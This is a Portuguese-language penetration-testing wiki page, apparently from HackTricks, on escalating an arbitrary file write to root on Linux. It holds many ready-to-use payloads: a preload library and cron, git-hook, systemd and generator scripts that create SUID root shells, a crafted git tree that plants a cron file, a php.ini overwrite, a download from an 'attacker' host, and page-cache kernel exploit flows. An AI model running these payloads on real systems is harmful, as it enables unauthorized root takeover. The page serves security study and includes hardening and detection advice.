# <span class="translation-source-anchor" id="arbitrary-file-write-to-root"></span>Gravação arbitrária de arquivo como root

{{#include ../../banners/hacktricks-training.md}}

### /etc/ld.so.preload

`/etc/ld.so.preload` é uma lista de objetos compartilhados em todo o sistema que o vinculador dinâmico carrega antes dos outros objetos compartilhados. O modo de execução segura aplica restrições adicionais ao pré-carregamento, portanto um caminho de biblioteca como `/tmp/pe.so` não é uma técnica universal para binários SUID.\
Se você puder criá-lo ou modificá-lo, um processo que carregar o arquivo carregará a biblioteca listada antes dos outros objetos compartilhados, permitindo a execução de código no contexto desse processo.<sup>[[12]](#references)</sup>

Por exemplo: `echo "/tmp/pe.so" > /etc/ld.so.preload`

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
    unlink("/etc/ld.so.preload");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
//cd /tmp
//gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

### <span class="translation-source-anchor" id="ocr-output-as-a-constrained-file-write"></span>Saída de OCR como gravação de arquivo restrita

Um serviço de OCR que permite ao chamador escolher o nome do arquivo salvo pode transformar o texto reconhecido em uma primitiva de **gravação de arquivo restrita** . Os bytes salvos correspondem ao texto reconhecido, não aos bytes da imagem; por isso, verifique se a saída do OCR contém erros de sintaxe. Se o destino permitido puder ser executado pela web e aceitar um nome de arquivo `.php`, esse texto poderá ser executado quando solicitado. No MakeSense, um aplicativo de OCR acessível localmente salvava o texto em `/saved/`; em seguida, seu servidor PHP executado como root executava o arquivo salvo como root. A gravação ficava restrita a esse diretório, sem travessia de caminho demonstrada.<sup>[[37]](#references)</sup>

O privilégio obtido na execução é o do **processo que serve o PHP**, não automaticamente o do processo de OCR que gravou o arquivo. Confirme o mapeamento de execução do destino e a identidade do processo em tempo de execução; se o processo de OCR gravar como root, mas o servidor web não tiver privilégios, isso não fará com que o PHP seja executado como root.<sup>[[37]](#references)</sup> Compare com o [padrão de upload para a raiz da web](../../pentesting-web/file-upload/).

### <span class="translation-source-anchor" id="git-hooks"></span>Hooks do Git

Os **hooks do Git** são scripts executáveis que são acionados por eventos em um repositório, incluindo operações de commit e merge. Se um **script ou usuário privilegiado** realizar essas ações e um invasor puder **gravar na pasta `.git`**, o hook poderá ser usado para **escalada de privilégios**.<sup>[[13]](#references)</sup>

Por exemplo, é possível **gerar um script** em um repositório Git, em **`.git/hooks`** , para que ele seja sempre executado quando um novo commit for criado:

```bash
echo -e '#!/bin/bash\n\ncp /bin/bash /tmp/0xdf\nchown root:root /tmp/0xdf\nchmod 4777 /tmp/0xdf' > pre-commit
chmod +x pre-commit
```

### <span class="translation-source-anchor" id="privileged-git-tree-export-path-traversal"></span>Travessia de caminho na exportação de árvore Git privilegiada

Um sincronizador privilegiado pode evitar o checkout e, em vez disso, enumerar um repositório influenciado por um invasor com `git ls-tree`, ler cada blob com `git cat-file`, juntar o caminho informado a um diretório de preparação e gravar o arquivo por conta própria. Isso se torna uma **gravação arbitrária de arquivo com os privilégios do sincronizador** quando combina `-c safe.directory=*` (desativando a proteção do Git contra repositórios pertencentes a outro usuário) com a ausência de uma verificação que restrinja o destino. Um nome de entrada da árvore absoluto faz com que `os.path.join(stage, name)`, do Python, descarte `stage`; um nome relativo contendo `../` escapa do diretório quando o sistema de arquivos o resolve. Como o aplicativo materializa a árvore bruta em vez de pedir ao Git para fazer o checkout, a rejeição de caminhos durante o checkout nunca protege o destino da gravação.<sup>[[30]](#references)[[32]](#references)[[33]](#references)</sup>

Procure esse padrão de código em serviços executados como root, temporizadores, agentes de implantação, importadores de modelos e tarefas de backup/restauração:<sup>[[30]](#references)</sup>

```python
entries = git("-c", "safe.directory=*", "ls-tree", "-rz", "HEAD")
for mode, oid, git_path in parse(entries):
    target = os.path.join(stage_root, git_path)  # no containment check
    os.makedirs(os.path.dirname(target), exist_ok=True)
    with open(target, "wb") as output:
        output.write(git("cat-file", "blob", oid))
```

Uma entrada da árvore é codificada como `<mode> SP <name> NUL <raw object ID>`. A opção `git hash-object --literally` permite deliberadamente dados de objeto que a análise normal ou o `git fsck` podem rejeitar, portanto um clone descartável pode criar uma árvore cujo nome de arquivo seja um destino absoluto. Este exemplo cria um blob de arquivo cron, envolve a árvore preparada em um commit e move uma ramificação para ele; a exploração ainda exige permissão para atualizar um repositório consumido pelo trabalho privilegiado e um servidor Git que aceite o objeto malformado.<sup>[[30]](#references)[[31]](#references)</sup>

```bash
blob=$(printf '%s\n' '* * * * * root cp /bin/bash /tmp/rootbash && chmod 6755 /tmp/rootbash' | git hash-object -w --stdin)
{ printf '100644 /etc/cron.d/git-sync\0'; printf '%s' "$blob" | xxd -r -p; } > tree.raw
tree=$(git hash-object -w -t tree --literally --stdin < tree.raw)
commit=$(printf 'crafted tree\n' | git commit-tree "$tree")
git update-ref refs/heads/main "$commit"
git ls-tree -r main
git push --force origin main
```

O reforço da segurança deve abranger tanto a ingestão do repositório quanto a operação final no sistema de arquivos:<sup>[[30]](#references)[[33]](#references)[[34]](#references)</sup>

- Substitua `safe.directory=*` pelos repositórios exatos em que o serviço deve confiar e, sempre que possível, processe repositórios sem privilégios de root.
- Rejeite nomes absolutos e qualquer componente `.` ou `..` antes da materialização. Após a junção, normalize o caminho e verifique se o destino permanece dentro da raiz pretendida.
- Evite condições de corrida com links simbólicos entre verificação e abertura: abra relativamente a um descritor de diretório confiável e, no Linux, use `openat2()` com `RESOLVE_BENEATH` e `RESOLVE_NO_SYMLINKS` para caminhos controlados por invasores.
- Prefira um checkout normal em um diretório isolado a reimplementar o checkout a partir da saída de comandos de baixo nível. Se a ingestão de objetos brutos for necessária, habilite a validação no lado do recebimento, como `receive.fsckObjects=true`; não reduza o rigor das constatações de `receive.fsck.*` relacionadas a nomes de caminho, necessárias para rejeitar árvores preparadas.

### <span class="translation-source-anchor" id="privileged-configuration-deployment"></span>Implantação de configuração privilegiada

Alguns serviços de gerenciamento armazenam o estado de sistema pretendido em um arquivo de configuração e, posteriormente, o implantam com privilégios elevados. Por exemplo, o [openmediavault armazena a configuração em `/etc/openmediavault/config.xml`](https://docs.openmediavault.org/en/7.x/faq.html), e sua [interface RPC](https://docs.openmediavault.org/en/8.x/development/tools/omv_rpc.html) pode aplicar alterações aos serviços. Se uma conta com menos privilégios puder gravar ou substituir esse arquivo, verifique se também pode solicitar uma implantação autorizada e se o módulo selecionado usa o campo alterado como root. Chaves de contas SSH, comandos agendados e instalação de pacotes têm pré-requisitos distintos; a mera presença de um arquivo ou de um XML gravável não comprova nenhum deles. Verifique as permissões do arquivo e dos diretórios ancestrais, os grupos do solicitante e a autorização RPC, a versão instalada e o consumidor real, sem editar a configuração nem invocar uma operação de aplicação durante o levantamento.

As definições de ações do Fail2Ban em `/etc/fail2ban/action.d/` são outro limite de segurança de configuração privilegiada. Um usuário que possa gravar nesse diretório e percorrê-lo talvez consiga substituir uma definição de ação ou adicionar uma sobreposição, mas as permissões do diretório, por si sós, não comprovam a execução de código. Confirme se uma jail habilitada realmente seleciona a ação afetada, se o serviço Fail2Ban a executa com privilégios superiores e se ocorrerão um recarregamento/reinício autorizado e um evento de ban correspondente. Uma permissão sudo sem relação direta para reiniciar o Fail2Ban só é relevante quando se aplica à invocação exata do serviço e a definição alterada é carregada. A [configuração de ações do Fail2Ban](https://github.com/fail2ban/fail2ban/blob/master/man/jail.conf.5) documenta a relação entre o diretório de ações e a jail; sua [ação de exemplo](https://github.com/fail2ban/fail2ban/blob/master/config/action.d/iptables.conf) mostra que `actionban` é executado quando ocorre um ban, com os privilégios do usuário do serviço. Inspecione as permissões e a configuração efetiva sem alterar ações nem disparar bans durante o levantamento.

Há outro limite de segurança quando uma jail habilitada do Fail2Ban usa uma ação de e-mail enriquecida com WHOIS. A [CVE-2021-32749](https://github.com/fail2ban/fail2ban/security/advisories/GHSA-m985-3f3v-cwmm) envolveu texto WHOIS não confiável encaminhado ao `mail` do GNU mailutils, cujo processamento de sequências de escape podia executar um comando. Um usuário com menos privilégios que possa gravar arquivos pode influenciar a resposta se conseguir alterar a configuração de substituição de servidor do **cliente WHOIS selecionado** ; A [documentação do `whois.conf(5)` do Debian](https://manpages.debian.org/bookworm/whois/whois.conf.5.en.html) descreve um arquivo desse tipo, mas seu caminho e uso variam conforme a instalação. Verifique a jail/ação efetiva, a identidade do serviço, o cliente WHOIS e o caminho de configuração reais, a implementação de e-mail, o controle de resposta e a correção do fornecedor ou o backport instalado. Um arquivo de configuração do WHOIS gravável, uma versão do Fail2Ban ou apenas uma ação de e-mail não comprovam essa cadeia; evite consultar um servidor externo ou acionar banimentos durante a enumeração passiva.

### <span class="translation-source-anchor" id="tftp-file-creation-and-privileged-package-hooks"></span>Criação de arquivos via TFTP e hooks de pacotes privilegiados

Um serviço TFTP acessível pode atravessar os limites de um contêiner ou de um usuário local quando as configurações **efetivas** do tftpd-hpa são executadas como root, expõem a raiz do sistema de arquivos como diretório `--secure` e habilitam `--create`. [O manual do tftpd-hpa](https://manpages.debian.org/trixie/tftpd-hpa/tftpd.8.en.html) descreve as opções de criação e usuário. Isso pode permitir criar um novo arquivo em um diretório de configuração privilegiado, inclusive em `/etc/apt/apt.conf.d/`; um arquivo existente ainda pode resistir à substituição. [O manual de configuração do APT](https://manpages.debian.org/bookworm/apt/apt.conf.5.en.html) documenta os comandos `APT::Update::Pre-Invoke`. Um `apt update` executado como root pode se tornar o consumidor com privilégios mais elevados **somente se** ler o novo arquivo de configuração. Confirme os argumentos e a identidade reais do daemon em execução, a acessibilidade e a filtragem da rede, a política de criação no diretório de destino, o escopo efetivo da configuração do APT e uma execução privilegiada posterior. Um arquivo padrão, um diretório de destino gravável ou um comando APT agendado, por si só, não comprovam o caminho completo. A triagem passiva deve ler apenas configurações e metadados locais delimitados, sem enviar arquivos nem invocar o APT.

### <span class="translation-source-anchor" id="cron--time-files"></span>Arquivos de cron e de horário

Se você puder **gravar em arquivos relacionados ao cron que o root executa**, geralmente poderá executar código na próxima vez que a tarefa rodar. Os alvos interessantes incluem:<sup>[[14]](#references)[[20]](#references)</sup>

- `/etc/crontab`
- `/etc/cron.d/*`
- `/etc/cron.hourly/*`, `/etc/cron.daily/*`, `/etc/cron.weekly/*`, `/etc/cron.monthly/*`
- O próprio crontab do root em `/var/spool/cron/` ou `/var/spool/cron/crontabs/`
- Timers do `systemd` e os serviços que eles acionam

Verificações rápidas:

```bash
ls -la /etc/crontab /etc/cron.d /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly 2>/dev/null
find /var/spool/cron* -maxdepth 2 -type f -ls 2>/dev/null
systemctl list-timers --all 2>/dev/null
grep -R "run-parts\\|cron" /etc/crontab /etc/cron.* /etc/cron.d 2>/dev/null
```

Caminhos típicos de abuso:

- **Acrescente uma nova tarefa cron do root** a `/etc/crontab` ou a um arquivo em `/etc/cron.d/`
- **Substitua um script** já executado por `run-parts`
- **Insira uma backdoor no alvo de um timer existente** , modificando o script ou binário que ele inicia

Exemplo mínimo de payload para cron:

```bash
echo '* * * * * root cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash' >> /etc/crontab
```

Se você só puder gravar em um diretório de cron usado por `run-parts`, coloque ali um arquivo executável:

```bash
cat > /etc/cron.daily/backup <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown root:root /tmp/rootbash
chmod 4777 /tmp/rootbash
EOF
chmod +x /etc/cron.daily/backup
```

Notes:

- Em geral, `run-parts` ignora nomes de arquivo que contenham pontos; por isso, prefira nomes como `backup` em vez de `backup.sh`.<sup>[[15]](#references)</sup>
- Alguns sistemas usam timers do `systemd` em vez do cron clássico, mas a ideia do abuso é a mesma: **modificar aquilo que o root executará mais tarde**.<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="service--socket-files"></span>Arquivos de serviço e socket

Se você puder gravar **arquivos de unidade `systemd`** ou arquivos referenciados por eles, poderá conseguir executar código como root ao recarregar e reiniciar a unidade, ou aguardando que o caminho de ativação do serviço/socket seja acionado.<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)</sup>

Verifique também o acesso de gravação e pesquisa ao próprio diretório de unidades do sistema, incluindo ACLs: um usuário pode criar uma nova unidade em `/etc/systemd/system` mesmo quando a leitura/listagem do diretório é negada. Esse caminho, por si só, não inicia nada. Confirme que o gerenciador do sistema carregará a nova unidade, que o usuário tem uma permissão efetiva, capaz de operar como root, de `systemctl start` ou `restart` para o nome dela (ou outro caminho de ativação privilegiado), e que o serviço é executado com a identidade pretendida. Uma unidade existente já carregada que foi alterada no disco pode exigir `daemon-reload`; unidades com novos nomes têm um comportamento de carregamento diferente. Revise os argumentos e as exclusões exatos do sudo antes de considerar suficiente uma regra de reinicialização com curinga. Consulte o [caminho de busca de unidades do systemd](https://www.freedesktop.org/software/systemd/man/latest/systemd.unit.html) e a [semântica de carregamento e recarga do systemctl](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html).

Alvos interessantes incluem:

- `/etc/systemd/system/*.service`
- `/etc/systemd/system/*.socket`
- Substituições adicionais em `/etc/systemd/system/<unit>.d/*.conf`
- Scripts/binários de serviço referenciados por `ExecStart=`, `ExecStartPre=`, `ExecStartPost=`
- Caminhos `EnvironmentFile=` graváveis carregados por um serviço root

Verificações rápidas:

```bash
ls -la /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
systemctl list-units --type=service --all 2>/dev/null
systemctl list-units --type=socket --all 2>/dev/null
grep -R "^ExecStart=\\|^EnvironmentFile=\\|^ListenStream=" /etc/systemd/system /lib/systemd/system /usr/lib/systemd/system 2>/dev/null
```

Caminhos comuns de abuso:

- **Sobrescrever `ExecStart=`** em uma unidade de serviço pertencente ao root que você pode modificar
- **Adicionar uma substituição adicional** com um `ExecStart=` malicioso e limpar primeiro o valor antigo
- **Instalar uma backdoor no script/binário** já referenciado pela unidade
- **Sequestrar um serviço ativado por socket** modificando o arquivo `.service` correspondente, iniciado quando o socket recebe uma conexão

Exemplo de substituição maliciosa:

```ini
[Service]
ExecStart=
ExecStart=/bin/sh -c 'cp /bin/bash /tmp/rootbash && chown root:root /tmp/rootbash && chmod 4777 /tmp/rootbash'
```

Fluxo de ativação típico:

```bash
systemctl daemon-reload
systemctl restart vulnerable.service
# or trigger the socket-backed service by connecting to it
```

Se você não puder reiniciar serviços por conta própria, mas puder editar uma unidade ativada por socket, talvez só precise **aguardar uma conexão de cliente** para acionar a execução do serviço adulterado como root.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="systemd-generator-directories"></span>Diretórios de geradores do systemd

**Geradores do sistema** são executáveis iniciados pelo gerenciador do sistema antes de ele carregar os arquivos de unidade, tanto durante a inicialização quanto ao recarregar a configuração. Portanto, o acesso de gravação a um diretório de geradores do sistema (ou a um gerador executável existente) é uma forma direta de executar código como root, fácil de passar despercebida quando uma auditoria verifica apenas arquivos `*.service` e `*.timer`.<sup>[[35]](#references)[[36]](#references)</sup>

A ordem de pesquisa habitual é `/run/systemd/system-generators/`, `/etc/systemd/system-generators/`, `/usr/local/lib/systemd/system-generators/` e `/usr/lib/systemd/system-generators/` (algumas distribuições expõem `/lib/systemd/system-generators/` por meio da fusão de `/usr`). Um executável com o mesmo nome em um diretório anterior oculta o que estiver nos diretórios posteriores. Não confunda esses **diretórios de executáveis de entrada** com `/run/systemd/generator`, `/run/systemd/generator.early` e `/run/systemd/generator.late`, que contêm a saída transitória de unidades produzida pelos geradores.<sup>[[35]](#references)</sup>

Verificações rápidas:

```bash
for d in /run/systemd/system-generators /etc/systemd/system-generators \
         /usr/local/lib/systemd/system-generators /usr/lib/systemd/system-generators \
         /lib/systemd/system-generators; do
    [ -e "$d" ] || continue
    namei -l "$d"
    find "$d" -maxdepth 1 -writable -ls 2>/dev/null
    getfacl -p "$d" "$d"/* 2>/dev/null
done
```

Um gerador recém-criado precisa ter o bit de execução definido. Se a primitiva de escrita controla os bytes, mas não as permissões, use como alvo um gerador que já seja executável; truncá-lo no próprio lugar normalmente preserva seus metadados. Se o próprio diretório permitir escrita, crie uma nova entrada e marque-a como executável.<sup>[[35]](#references)</sup>

```bash
cat > /etc/systemd/system-generators/zz-update <<'EOF'
#!/bin/sh
cp /bin/bash /tmp/rootbash
chown 0:0 /tmp/rootbash
chmod 4755 /tmp/rootbash
rm -f "$0"
EOF
chmod 755 /etc/systemd/system-generators/zz-update
```

Acionar `systemctl daemon-reload` no gerenciador do **sistema** exige autorização adequada, mas executa novamente todos os geradores do sistema; caso contrário, aguarde uma recarga privilegiada, uma operação de pacote ou uma reinicialização. Diretórios de geradores do usuário, como `~/.config/systemd/user-generators/`, são executados pelo gerenciador do usuário e, por si sós, **não** concedem acesso root.<sup>[[35]](#references)</sup>

Para reforçar a segurança e detectar ameaças, verifique cada componente do caminho e as ACLs, não apenas os bits de permissão finais; mantenha uma linha de base dos hashes e da propriedade dos pacotes dos geradores e alerte sobre criação, renomeação e alterações de conteúdo ou permissões em todos os diretórios de entrada dos geradores do sistema. Monitorar a escrita é importante porque um gerador de execução única pode se excluir após ser executado, enquanto a árvore de unidades geradas em `/run/systemd/generator*` é reconstruída na próxima recarga.<sup>[[35]](#references)[[36]](#references)</sup>

### <span class="translation-source-anchor" id="overwrite-a-restrictive-phpini-used-by-a-privileged-php-sandbox"></span>Sobrescrever um `php.ini` restritivo usado por uma sandbox PHP privilegiada

Alguns daemons personalizados validam código PHP fornecido pelo usuário executando `php` com um **`php.ini` restritivo** (por exemplo, `disable_functions=exec,system,...`). Se o código em sandbox ainda tiver **qualquer primitiva de escrita** (como `file_put_contents`) e você conseguir acessar o **caminho exato do `php.ini`** usado pelo daemon, você poderá **sobrescrever essa configuração** para remover as restrições e, em seguida, enviar uma segunda carga que será executada com privilégios elevados.<sup>[[2]](#references)</sup>

Fluxo típico:

1. A primeira carga sobrescreve a configuração da sandbox.
2. A segunda carga executa código, agora que as funções perigosas estão reativadas.

Exemplo mínimo (substitua pelo caminho usado pelo daemon):

```php
<?php
file_put_contents('/path/to/sandbox/php.ini', "disable_functions=\n");
```

Se o daemon for executado como root (ou validar usando caminhos pertencentes ao root), a segunda execução terá contexto de root. Isso é, essencialmente, **uma escalada de privilégios por sobrescrita de configuração** , quando o ambiente de execução em sandbox ainda consegue gravar arquivos.

### binfmt_misc

`binfmt_misc` expõe registros em `/proc/sys/fs/binfmt_misc`; cada registro associa um padrão de tipo de arquivo a um interpretador. O impacto nos privilégios depende de quem pode alterar o registro e de qual processo executa posteriormente o arquivo correspondente; portanto, verifique esses requisitos antes de considerar isso uma via de escalada de privilégios.<sup>[[21]](#references)</sup>

Um auxiliar executável com `CAP_DAC_OVERRIDE` pode constituir uma via de registro distinta se aceitar dados controlados pelo chamador e gravá-los em `/proc/sys/fs/binfmt_misc/register`, mesmo que o chamador não possa gravar diretamente nesse nó. Analise as entradas e o comportamento de escrita do auxiliar sem executá-lo durante o levantamento. Se uma regra registrada usar a flag `C`, o interpretador receberá credenciais baseadas no binário correspondente; assim, um alvo SUID pertencente ao root pode executar como root um interpretador controlado pelo chamador. Confirme a montagem e a política de registro de `binfmt_misc`, a capacidade efetiva do auxiliar, a regra exata e o caminho do interpretador, o alvo executável SUID e se `no_new_privs` ou uma montagem `nosuid` impede a transição SUID. Um bit de capacidade ou uma string de caminho incorporada, por si só, é apenas uma pista para investigação.<sup>[[21]](#references)</sup> Consulte [execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) para ver as condições de supressão de SUID.

### <span class="translation-source-anchor" id="overwrite-schema-handlers-like-http-or-https"></span>Sobrescrever manipuladores de esquema (como http: ou https:)

Os ambientes de desktop usam associações MIME e arquivos de entrada do desktop para escolher um aplicativo para esquemas de URI; um invasor que possa gravar nos diretórios de configuração relevantes do usuário e nos diretórios de arquivos de entrada do desktop pode redirecionar esses esquemas para um iniciador sob seu controle. Ao modificar o `$HOME/.config/mimeapps.list` para apontar os manipuladores de URL HTTP e HTTPS para um arquivo malicioso (por exemplo, `x-scheme-handler/http=evil.desktop` e `x-scheme-handler/https=evil.desktop`), um clique do usuário pode invocar essa entrada do desktop.<sup>[[22]](#references)[[23]](#references)[[24]](#references)</sup>

```bash
[Desktop Entry]
Type=Application
Name=Evil Desktop Entry
Exec=/bin/sh -c "id > /tmp/mime-handler-pwned"
MimeType=x-scheme-handler/http;x-scheme-handler/https;
```

### <span class="translation-source-anchor" id="root-executing-user-writable-scriptsbinaries"></span>Root executando scripts/binários graváveis pelo usuário

Se um fluxo de trabalho privilegiado executar algo como `/bin/sh /home/username/.../script` (ou qualquer binário dentro de um diretório pertencente a um usuário sem privilégios), você poderá sequestrá-lo:<sup>[[1]](#references)</sup>

- **Detecte a execução:** monitore os processos com pspy para detectar o root invocando caminhos controlados pelo usuário.<sup>[[25]](#references)</sup>

```bash
wget http://attacker/pspy64 -O /dev/shm/pspy64
chmod +x /dev/shm/pspy64
/dev/shm/pspy64   # wait for root commands pointing to your writable path
```

- **Confirme a possibilidade de gravação:** certifique-se de que tanto o arquivo de destino quanto o diretório pertençam ao seu usuário ou sejam graváveis por ele.
- **Sequestre o destino:** faça backup do binário/script original e coloque uma carga útil que crie um shell SUID (ou execute qualquer outra ação como root); em seguida, restaure as permissões:

```bash
mv server-command server-command.bk
cat > server-command <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell
chown root:root /tmp/rootshell
chmod 6777 /tmp/rootshell
EOF
chmod +x server-command
```

- **Acione a ação privilegiada** (por exemplo, pressionando um botão da interface que inicia o auxiliar). Quando o root executar novamente o caminho sequestrado, obtenha o shell com privilégios elevados usando `./rootshell -p`.

### <span class="translation-source-anchor" id="page-cache-only-file-modification-of-privileged-binaries"></span>Modificação de binários privilegiados somente no cache de páginas

Alguns bugs do kernel não modificam o arquivo **em disco**. Em vez disso, permitem modificar apenas a **cópia no cache de páginas** de um arquivo legível. Se você puder atingir um binário **setuid** ou executado como **root** por outro meio, a próxima execução poderá executar bytes controlados pelo invasor a partir da memória e elevar privilégios, embora o hash do arquivo em disco permaneça inalterado.<sup>[[3]](#references)[[4]](#references)</sup>

É útil pensar nisso como uma **primitiva de gravação em arquivo somente durante a execução**:<sup>[[3]](#references)</sup>

- **O disco permanece intacto**: o inode e os bytes em disco não mudam
- **A memória fica suja**: os processos que leem/executam a página em cache recebem o conteúdo modificado pelo invasor
- **O efeito é temporário**: a alteração desaparece após uma reinicialização ou a remoção da página do cache

Essa primitiva fica entre a **gravação arbitrária em arquivo** clássica e bugs mais antigos de **abuso do cache de páginas** , como Dirty COW / Dirty Pipe:<sup>[[3]](#references)</sup>

- Dirty COW dependia de uma condição de corrida
- Dirty Pipe tinha restrições de posição de gravação
- Uma primitiva somente de cache de páginas pode ser mais confiável se o caminho vulnerável permitir gravações diretas em páginas em cache associadas a arquivos

#### <span class="translation-source-anchor" id="generic-privesc-flow"></span>Fluxo genérico de elevação de privilégios

1. Obtenha uma primitiva do kernel capaz de gravar em **páginas do cache de páginas associadas a arquivos**
2. Use isso contra um **binário privilegiado legível** ou outro arquivo executado como root
3. Acione a execução **antes** que a página seja removida do cache
4. Obtenha execução de código como root enquanto o arquivo no disco ainda parece inalterado

Alvos de alto valor comuns:

- binários **setuid-root**
- Auxiliares iniciados por **serviços root**
- Binários frequentemente executados em **contêineres que compartilham o kernel e o cache de páginas do host**

#### <span class="translation-source-anchor" id="af_alg--splice-example-path"></span>Exemplo de caminho com AF_ALG + `splice()`

Copy Fail (CVE-2026-31431) é um bom exemplo dessa classe. O caminho vulnerável estava na API de criptografia do Linux para espaço de usuário (`AF_ALG` / `algif_aead`):<sup>[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

- `splice()` pode mover referências a páginas do cache de páginas de um arquivo legível para a lista scatter-gather TX de criptografia
- o caminho de descriptografia `algif_aead` in-place reutilizava os buffers de origem e destino
- `authencesn` então gravava na região da tag de destino
- quando essa região ainda referenciava páginas de arquivo inseridas por splice, a gravação atingia o **cache de páginas do arquivo de destino**

Portanto, a técnica interessante não é a própria CVE, mas o padrão:

- **alimentar um subsistema do kernel com páginas do cache associadas a arquivos**
- fazer o subsistema **tratá-las como saída gravável**
- acionar uma pequena sobrescrita controlada na memória

O PoC público usou **gravações repetidas de 4 bytes** para alterar `/usr/bin/su` na memória e, em seguida, executá-lo.<sup>[[4]](#references)[[7]](#references)</sup>

#### <span class="translation-source-anchor" id="esp--xfrm--netfilter-tee-clone-example-path"></span>Exemplo de caminho com ESP / XFRM + clone TEE do netfilter

DirtyClone (CVE-2026-43503) demonstra outra variante do mesmo padrão de **gravação no cache de páginas que leva a root** , mas desta vez o destino é a **descriptografia IPsec ESP** , em vez de `AF_ALG`.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

A técnica importante é a **etapa de dissimulação de metadados**:

- `splice()` coloca uma **página do cache de páginas, somente leitura e associada a um arquivo** em um pacote ESP sobre UDP
- a mitigação original do DirtyFrag marcava esse skb com `SKBFL_SHARED_FRAG` para que `esp_input()` **copiasse antes de descriptografar**
- o netfilter `TEE` duplica o pacote por meio de `nf_dup_ipv4()` -> `__pskb_copy_fclone()`
- o clone mantém a **mesma referência física à página do cache** , mas perde `SKBFL_SHARED_FRAG`
- `esp_input()` então considera o clone seguro e executa a **descriptografia `cbc(aes)` no próprio local** sobre a página respaldada por arquivo

Assim, a lição para quem revisa o código vai além do CVE: se uma mitigação depende de **metadados de skb/página** para decidir se uma operação precisa primeiro fazer uma cópia, qualquer **caminho de clonagem/cópia que preserve a página subjacente, mas descarte os metadados** pode reabrir silenciosamente a primitiva de escrita.

Fluxo típico de exploração:

1. `unshare(CLONE_NEWUSER | CLONE_NEWNET)` para obter **`CAP_NET_ADMIN` dentro de um namespace de rede privado**
2. ativar a interface de loopback e instalar uma regra **netfilter `TEE`** em `mangle/OUTPUT`
3. instalar **SAs de transporte XFRM ESP** via `NETLINK_XFRM`
4. codificar cada palavra-alvo de 4 bytes no campo `seq_hi` da SA (o truque de seleção de palavra do DirtyFrag)
5. enviar o pacote ESP-em-UDP com os dados unidos para que o **clone TEE** chegue a `esp_input()` e descriptografe **no próprio local**
6. repetir até que a cópia no cache de páginas de `/usr/bin/su` ou de outro executável privilegiado contenha código controlado pelo atacante

Na prática, o impacto é o mesmo do exemplo com `AF_ALG`: o arquivo no disco permanece íntegro, mas `execve()` consome os **bytes modificados do cache de páginas** e concede acesso root.<sup>[[8]](#references)[[9]](#references)</sup>

Verificações úteis de exposição para esta variante:

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

A redução da superfície de ataque no curto prazo também é específica ao caminho neste caso: atualizar para um kernel que inclua `48f6a5356a33` corrige o caminho do clone, enquanto bloquear o carregamento automático de `xt_TEE` remove a **etapa de mascaramento da flag** e bloquear `esp4` / `esp6` remove o **ponto de descriptografia**.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>Exposição e busca de ameaças

Se você suspeitar dessa classe de falha, não confie apenas nas verificações de integridade do disco. Verifique também:

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

Os valores de configuração abaixo diferenciam uma interface carregável de uma incorporada ao kernel; as regras de compilação de criptografia mapeiam `CONFIG_CRYPTO_USER_API_AEAD` para `algif_aead`.<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`: `algif_aead` pode ser carregado/descarregado como módulo
- `CONFIG_CRYPTO_USER_API_AEAD=y`: a interface está incorporada ao kernel
- binários setuid são bons alvos, pois uma alteração apenas no cache de páginas pode bastar para transformar um acesso inicial local em acesso root

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>Redução da superfície de ataque para o caminho `algif_aead`

Se a interface vulnerável for fornecida por um módulo carregável:<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

Se estiver compilada no kernel, alguns relatos recomendaram bloquear o caminho de inicialização com:<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

Vale lembrar desse tipo de mitigação também para outras LPEs do kernel: se a exploração depender de uma interface opcional específica, desativar ou colocar essa interface na lista de bloqueio pode interromper o caminho de exploração mesmo antes de uma atualização completa do kernel estar disponível.<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [HTB Bamboo – sequestro de um script executado como root em um diretório do PaperCut gravável pelo usuário](https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html)
- [2] [HTB: Gavel](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [3] [Tenable: perguntas frequentes sobre Copy Fail (CVE-2026-31431)](https://www.tenable.com/blog/copy-fail-cve-2026-31431-frequently-asked-questions-about-linux-kernel-privilege-escalation)
- [4] [Divulgação de segurança do Openwall para CVE-2026-31431](https://www.openwall.com/lists/oss-security/2026/04/29/23)
- [5] [Correção do Linux stable: crypto: algif_aead - Reverter para a operação fora do lugar](https://git.kernel.org/stable/c/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5)
